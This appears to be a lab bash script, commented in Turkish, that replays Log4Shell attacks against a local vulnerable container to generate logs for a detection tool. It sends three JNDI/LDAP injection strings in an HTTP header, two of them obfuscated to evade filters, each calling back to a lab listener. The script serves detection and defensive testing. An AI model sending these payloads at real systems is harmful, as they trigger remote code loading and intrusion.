#!/usr/bin/env bash
# =============================================================================
# attack_replay.sh — Log4Shell saldirisinin IZOLE LAB'DA yeniden canlandirilmasi
# -----------------------------------------------------------------------------
# AMAC   : Zafiyetli uygulamaya (yalnizca 127.0.0.1:8080) Log4Shell IoC'si
#          iceren istekler gondererek tespit araci icin GERCEK log uretmek.
# KAPSAM : Hedef SADECE kendi lab konteynerinizdir (yonerge kirmizi cizgisi).
#
# Kullanim:
#   docker compose up -d
#   bash lab/attack_replay.sh
# =============================================================================
set -u

TARGET="http://127.0.0.1:8080"
CALLBACK="172.28.0.9:1389"   # lab ici pasif dinleyici (payload servis etmez)

echo "[*] Hedef: $TARGET  (yalnizca izole lab)"

# Kamuya acik IoC yukleri (kod/zararli yazilim icermez).
payloads=(
  "\${jndi:ldap://${CALLBACK}/a}"
  "\${\${lower:j}ndi:\${lower:l}dap://${CALLBACK}/b}"
  "\${\${::-j}\${::-n}\${::-d}\${::-i}:ldap://${CALLBACK}/c}"
)

for p in "${payloads[@]}"; do
  echo "[>] Gonderiliyor: $p"
  curl -s -o /dev/null --max-time 5 -H "X-Api-Version: $p" "$TARGET" || \
    echo "    (yanit beklenmiyor, log uretildi)"
  sleep 0.4
done

echo
echo "[+] Bitti. Uretilen izler:"
echo "    - Uygulama logu : docker logs lab-vuln-app"
echo "    - Callback logu : lab/out/conn.log"
echo
echo "Sonra tespit araciyla tarayin:"
echo "    python detector.py --conn lab/out/conn.log --pretty"
